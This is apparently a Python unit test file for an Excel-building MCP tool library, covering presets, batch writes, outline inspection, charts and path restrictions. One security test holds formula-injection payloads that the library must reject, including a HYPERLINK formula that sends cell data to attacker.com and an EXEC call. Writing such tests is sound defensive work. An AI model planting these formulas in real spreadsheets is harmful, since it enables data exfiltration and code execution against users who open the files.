"""Tests for single-pass batch workbook building, presets, and outline inspection."""

from __future__ import annotations

import os
import tempfile
from typing import Any, cast
import unittest
from unittest.mock import patch

import openpyxl

from excel_mcp.core.builder import SheetSpec, build_single_pass_workbook
from excel_mcp.core.calculations import FormulaSecurityError
from excel_mcp.core.data import batch_write_matrix
from excel_mcp.core.presets import PRESETS, get_preset
from excel_mcp.core.search import inspect_workbook_outline
from excel_mcp.exceptions.exception_core import SheetNotFoundError, ValidationError
from excel_mcp.tools.batch_tools import (
    build_workbook,
)


class TestBatchTools(unittest.TestCase):
    """Test suite for batch builder, presets, and lightweight outline inspection."""

    def setUp(self) -> None:
        self.temp_dir = tempfile.TemporaryDirectory()
        self._env_patch = patch.dict(os.environ, {"EXCEL_MCP_DIRS": self.temp_dir.name})
        self._env_patch.start()

    def tearDown(self) -> None:
        self._env_patch.stop()
        self.temp_dir.cleanup()

    def test_presets_exist(self) -> None:
        """Verify all standard presets exist with required styling attributes."""
        for name in ["corporate", "financial", "modern", "compact"]:
            self.assertIn(name, PRESETS)
            preset = get_preset(name)
            self.assertIn("font_name", preset)
            self.assertIn("header_fill", preset)
            self.assertIn("header_font_color", preset)
            self.assertIn("zebra_fill", preset)
            self.assertIn("currency_format", preset)

    def test_get_preset_validation_and_normalization(self) -> None:
        """Verify get_preset defaults on None, normalizes casing/spaces, and rejects invalid names."""
        self.assertEqual(get_preset(None)["name"], "corporate")
        self.assertEqual(get_preset("  FINANCIAL ")["name"], "financial")

        for invalid in ("", "   ", "nonexistent_preset"):
            with self.assertRaises(ValidationError) as ctx:
                get_preset(invalid)
            self.assertIn("corporate", str(ctx.exception))
            self.assertIn("financial", str(ctx.exception))

    def test_build_workbook_rejects_unknown_preset_and_normalizes_valid_preset(
        self,
    ) -> None:
        """Verify build_single_pass_workbook and build_workbook reject invalid presets and normalize preset_applied."""
        bad_path = os.path.join(self.temp_dir.name, "bad_preset.xlsx")
        with self.assertRaises(ValidationError):
            build_single_pass_workbook(
                filename=bad_path,
                sheets=[{"name": "Data", "headers": ["A"], "rows": [[1]]}],
                preset="nonexistent_preset",
            )
        self.assertFalse(os.path.exists(bad_path))

        tool_res = build_workbook(
            filename=bad_path,
            sheets=[{"name": "Data", "headers": ["A"], "rows": [[1]]}],
            preset=cast(Any, "nonexistent_preset"),
        )
        self.assertEqual(tool_res["status"], "error")
        self.assertEqual(tool_res["error_type"], "ValidationError")
        self.assertIn("Unknown preset", tool_res["message"])

        norm_path = os.path.join(self.temp_dir.name, "normalized_preset.xlsx")
        result = build_single_pass_workbook(
            filename=norm_path,
            sheets=[{"name": "Data", "headers": ["A"], "rows": [[1]]}],
            preset="  Modern ",
        )
        self.assertEqual(result.preset_applied, "modern")

    def test_build_single_pass_workbook(self) -> None:
        """Verify single-pass workbook creation with headers, data, zebra styles, and totals."""
        wb_path = os.path.join(self.temp_dir.name, "test_report.xlsx")
        sheets = [
            {
                "name": "Revenue",
                "title": "ANNUAL REVENUE 2026",
                "headers": ["Quarter", "Target", "Actual"],
                "rows": [
                    ["Q1", 100000, 115000],
                    ["Q2", 120000, 128000],
                    ["Q3", 130000, 135000],
                ],
                "currency_columns": [1, 2],
                "auto_totals": [1, 2],
            },
            {
                "name": "Headcount",
                "headers": ["Department", "Employees"],
                "rows": [
                    ["Engineering", 45],
                    ["Sales", 30],
                    ["Marketing", 15],
                ],
                "auto_totals": [1],
            },
        ]

        result = build_single_pass_workbook(
            filename=wb_path,
            sheets=sheets,
            preset="financial",
            auto_fit=True,
        )

        self.assertEqual(result.total_rows_inserted, 6)
        self.assertEqual(len(result.sheets_created), 2)
        self.assertTrue(os.path.exists(wb_path))

        # Inspect generated workbook with openpyxl
        wb = openpyxl.load_workbook(wb_path)
        self.assertIn("Revenue", wb.sheetnames)
        self.assertIn("Headcount", wb.sheetnames)

        rev_ws = wb["Revenue"]
        # Title banner check
        self.assertEqual(rev_ws.cell(row=1, column=1).value, "ANNUAL REVENUE 2026")
        # Check auto totals formula
        # Row 1 is banner, Row 2 is blank, Row 3 is headers, Rows 4,5,6 are data, Row 7 is Total
        total_cell = rev_ws.cell(row=7, column=2)
        self.assertTrue(str(total_cell.value).startswith("=SUM(B4:B6)"))

    def test_inspect_workbook_outline(self) -> None:
        """Verify lightweight outline inspection without loading entire cell matrices."""
        wb_path = os.path.join(self.temp_dir.name, "outline_test.xlsx")
        sheets = [
            {
                "name": "DataSheet",
                "headers": ["ID", "Name", "Score"],
                "rows": [
                    [1, "Alice", 95],
                    [2, "Bob", 88],
                ],
            }
        ]
        build_single_pass_workbook(filename=wb_path, sheets=sheets, preset="modern")

        outline = inspect_workbook_outline(wb_path)
        self.assertEqual(outline.sheet_count, 1)
        self.assertEqual(outline.sheets[0].name, "DataSheet")
        self.assertIn("ID", outline.sheets[0].headers)
        self.assertIn("Score", outline.sheets[0].headers)

    def test_batch_write_matrix(self) -> None:
        """Verify atomic 2D matrix writing."""
        wb_path = os.path.join(self.temp_dir.name, "batch_test.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[{"name": "Grid", "headers": ["A", "B", "C"], "rows": [[1, 2, 3]]}],
        )

        write_res = batch_write_matrix(
            filename=wb_path,
            sheet_name="Grid",
            start_cell="B5",
            data_matrix=[
                ["Data 1", 100],
                ["Data 2", 200],
            ],
        )

        self.assertEqual(write_res.rows_affected, 2)
        self.assertEqual(write_res.columns_affected, 2)
        self.assertEqual(write_res.cells_updated, 4)

        wb = openpyxl.load_workbook(wb_path)
        ws = wb["Grid"]
        self.assertEqual(ws["B5"].value, "Data 1")
        self.assertEqual(ws["C5"].value, 100)
        self.assertEqual(ws["B6"].value, "Data 2")
        self.assertEqual(ws["C6"].value, 200)

    def test_batch_write_invalid_sheet_name_raises(self) -> None:
        """Verify batch_write_matrix raises SheetNotFoundError if sheet does not exist."""
        wb_path = os.path.join(self.temp_dir.name, "missing_sheet.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[{"name": "ValidSheet", "rows": [[1]]}],
        )
        with self.assertRaises(SheetNotFoundError):
            batch_write_matrix(
                filename=wb_path,
                sheet_name="NonExistentSheet",
                start_cell="A1",
                data_matrix=[[10]],
            )

    def test_formula_injection_prevention(self) -> None:
        """Verify dangerous formula patterns are rejected in batch matrix and build."""
        wb_path = os.path.join(self.temp_dir.name, "formula_sec.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[{"name": "SecSheet", "rows": [[1]]}],
        )

        # 1. Reject dangerous functions in batch_write_matrix
        with self.assertRaises(FormulaSecurityError):
            batch_write_matrix(
                filename=wb_path,
                sheet_name="SecSheet",
                start_cell="A1",
                data_matrix=[['=EXEC("calc.exe")']],
            )

        # 2. Reject injection patterns in build_single_pass_workbook
        with self.assertRaises(FormulaSecurityError):
            build_single_pass_workbook(
                filename=os.path.join(self.temp_dir.name, "bad_build.xlsx"),
                sheets=[
                    {
                        "name": "Exploit",
                        "rows": [['=HYPERLINK("http://attacker.com?data=" & A1)']],
                    }
                ],
            )

    def test_outline_header_detection_with_title_banner(self) -> None:
        """Verify outline inspection detects headers on row 3 when row 1 is a title banner."""
        wb_path = os.path.join(self.temp_dir.name, "banner_outline.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[
                {
                    "name": "Report",
                    "title": "EXECUTIVE SUMMARY",
                    "headers": ["Department", "Budget", "Actual"],
                    "rows": [["IT", 50000, 48000]],
                }
            ],
        )

        outline = inspect_workbook_outline(wb_path)
        sheet = outline.sheets[0]
        self.assertEqual(sheet.header_row, 3)
        self.assertEqual(sheet.headers, ["Department", "Budget", "Actual"])

    def test_chart_failure_does_not_corrupt_sheet_cells(self) -> None:
        """Verify chart rendering exceptions produce warnings without polluting sheet cells."""
        wb_path = os.path.join(self.temp_dir.name, "chart_warn.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[
                {
                    "name": "ChartSheet",
                    "headers": ["A", "B"],
                    "rows": [[1, 2]],
                    "chart": {
                        "type": "bar",
                        "data_column": 999,
                    },  # out of bounds column
                }
            ],
        )
        self.assertTrue(os.path.exists(wb_path))
        wb = openpyxl.load_workbook(wb_path)
        ws = wb["ChartSheet"]
        for row in ws.iter_rows(values_only=True):
            for cell_val in row:
                if cell_val is not None:
                    self.assertNotIn("Chart generation error", str(cell_val))
        wb.close()

    def test_tool_wrapper_security(self) -> None:
        """Verify MCP batch tool security rejects forbidden paths."""
        res = build_workbook(
            filename="/etc/forbidden_excel.xlsx",
            sheets=[{"name": "S", "rows": [[1]]}],
        )
        self.assertEqual(res["status"], "error")
        self.assertIn("Access denied", res["message"])
        self.assertEqual(res["error_type"], "PermissionError")

    def test_build_workbook_uniform_font_override_and_navigation(self) -> None:
        """Verify uniform font overrides, <=12pt banners, and freeze/filter settings."""
        target = os.path.join(self.temp_dir.name, "uniform_arial.xlsx")
        res = build_workbook(
            filename=target,
            preset="corporate",
            font_name="Arial",
            font_size=11,
            sheets=[
                {
                    "name": "Ledger",
                    "title": "MONTHLY LEDGER",
                    "headers": ["Item", "Amount"],
                    "rows": [["Hosting", 120.0], ["Domain", 20.0]],
                    "auto_totals": [1],
                    "freeze_panes": "A4",
                    "auto_filter": True,
                }
            ],
        )
        self.assertEqual(res["status"], "success")
        wb = openpyxl.load_workbook(target)
        ws = wb["Ledger"]
        self.assertEqual(ws["A1"].font.name, "Arial")
        self.assertLessEqual(ws["A1"].font.size, 12)
        self.assertEqual(ws["A3"].font.name, "Arial")
        self.assertEqual(ws["A3"].font.size, 11)
        self.assertEqual(ws["A4"].font.name, "Arial")
        self.assertEqual(ws["A4"].font.size, 11)
        self.assertEqual(ws["B6"].font.name, "Arial")
        self.assertEqual(ws["B6"].font.size, 11)
        self.assertEqual(ws.freeze_panes, "A4")
        self.assertEqual(ws.auto_filter.ref, "A3:B5")
        wb.close()

    def test_build_workbook_dynamic_totals_validations_and_multi_charts(self) -> None:
        """Verify per-column auto_totals aggregations, inline data_validations, and charts list."""
        target = os.path.join(self.temp_dir.name, "dynamic_report.xlsx")
        res = build_workbook(
            filename=target,
            sheets=[
                {
                    "name": "KPI",
                    "headers": ["Status", "Revenue", "Margin", "Items", "Sub"],
                    "rows": [
                        ["Open", 1000.0, 0.25, 2, 500.0],
                        ["Closed", 2000.0, 0.35, 4, 700.0],
                    ],
                    "auto_totals": {
                        "Revenue": "SUM",
                        "Margin": "AVERAGE",
                        "Items": "MAX",
                        "Sub": "SUBTOTAL",
                    },
                    "data_validations": [
                        {
                            "range": "A2:A3",
                            "type": "list",
                            "formula1": '"Open,Closed"',
                        }
                    ],
                    "charts": [
                        {
                            "type": "bar",
                            "title": "Revenue",
                            "data_column": 2,
                            "label_column": 1,
                        },
                        {
                            "type": "line",
                            "title": "Margin",
                            "data_column": 3,
                            "label_column": 1,
                            "position": "G2",
                        },
                    ],
                }
            ],
        )
        self.assertEqual(res["status"], "success")
        self.assertEqual(res["data"]["charts_created"], 2)

        wb = openpyxl.load_workbook(target)
        ws = wb["KPI"]
        self.assertEqual(ws["B4"].value, "=SUM(B2:B3)")
        self.assertEqual(ws["C4"].value, "=AVERAGE(C2:C3)")
        self.assertEqual(ws["D4"].value, "=MAX(D2:D3)")
        self.assertEqual(ws["E4"].value, "=SUBTOTAL(9,E2:E3)")
        self.assertEqual(len(ws.data_validations.dataValidation), 1)
        self.assertEqual(
            ws.data_validations.dataValidation[0].formula1, '"Open,Closed"'
        )
        self.assertEqual(len(ws._charts), 2)
        wb.close()

    def test_build_workbook_zero_validation_json_totals_and_failed_chart_count(
        self,
    ) -> None:
        """Verify formula1=0 validation, stringified JSON auto_totals keys, and chart count."""
        target = os.path.join(self.temp_dir.name, "edge_cases.xlsx")
        res = build_workbook(
            filename=target,
            sheets=[
                {
                    "name": "Edges",
                    "headers": ["Item", "Qty", "Price"],
                    "rows": [["Pen", 0, 2.5], ["Book", 5, 10.0]],
                    "auto_totals": {"1": "SUM", "Price": "AVERAGE"},
                    "data_validations": [
                        {
                            "range": "B2:B3",
                            "validation_type": "whole",
                            "operator": "greaterThanOrEqual",
                            "formula1": 0,
                        }
                    ],
                    "charts": {
                        "type": "bar",
                        "title": "Bad",
                        "data_column": 999,
                    },
                }
            ],
        )
        self.assertEqual(res["status"], "success")
        self.assertEqual(res["data"]["charts_created"], 0)
        self.assertTrue(res["data"]["warnings"])

        wb = openpyxl.load_workbook(target)
        ws = wb["Edges"]
        self.assertEqual(ws["B4"].value, "=SUM(B2:B3)")
        self.assertEqual(ws["C4"].value, "=AVERAGE(C2:C3)")
        self.assertEqual(len(ws.data_validations.dataValidation), 1)
        self.assertEqual(ws.data_validations.dataValidation[0].formula1, "0")
        wb.close()

    def test_build_workbook_validates_sheet_specs_and_names(self) -> None:
        """Verify SheetSpec validation, sheet name rules, and duplicate sheet rejection."""
        with self.assertRaises(Exception):
            SheetSpec.model_validate({"name": "Bad", "rows": "not-a-list"})

        target = os.path.join(self.temp_dir.name, "invalid_spec.xlsx")
        with self.assertRaises(ValidationError):
            build_single_pass_workbook(
                filename=target,
                sheets=cast(Any, [{"name": "Bad", "rows": "not-a-list"}]),
            )

        with self.assertRaises(ValidationError):
            build_single_pass_workbook(
                filename=target,
                sheets=[{"name": "Invalid/Name", "rows": [[1]]}],
            )

        with self.assertRaises(ValidationError):
            build_single_pass_workbook(
                filename=target,
                sheets=[
                    {"name": "Summary", "rows": [[1]]},
                    {"name": "summary", "rows": [[2]]},
                ],
            )


if __name__ == "__main__":
    unittest.main()
